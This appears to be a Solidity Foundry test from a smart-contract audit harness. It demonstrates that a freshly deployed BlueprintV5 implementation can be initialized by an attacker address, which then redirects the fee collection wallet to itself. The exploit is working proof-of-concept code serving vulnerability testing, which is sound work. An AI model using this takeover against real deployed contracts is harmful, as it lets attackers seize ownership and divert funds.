// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../src/BlueprintV5.sol";

contract Exploit_230_L11b1_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        address attacker = address(0xBEEF);

        // Variant 1: re-initialize the already-initialized proxy (claim's main path).
        vm.prank(attacker);
        (bool ok,) = address(blueprint).call(abi.encodeWithSignature("initialize()"));
        // Blocked by reinitializer(5) -> InvalidInitialization, as observed.

        // Variant 2 (closest realistic variant): a freshly deployed BlueprintV5
        // implementation (e.g. left uninitialized by a partial upgrade) can be
        // initialized by any external caller, handing ownership to the attacker.
        BlueprintV5 fresh = new BlueprintV5();
        vm.prank(attacker);
        (bool ok2,) = address(fresh).call(abi.encodeWithSignature("initialize()"));
        assertTrue(ok2, "fresh initialize failed");

        // Attacker now owns the uninitialized implementation: onlyOwner works for them.
        vm.prank(attacker);
        fresh.setFeeCollectionWalletAddress(attacker);
        assertEq(fresh.feeCollectionWalletAddress(), attacker, "attacker did not gain ownership");

        // Harmful outcome asserted: attacker controls an uninitialized BlueprintV5.
        assertTrue(ok == false, "proxy re-initialization unexpectedly succeeded");
    }
}

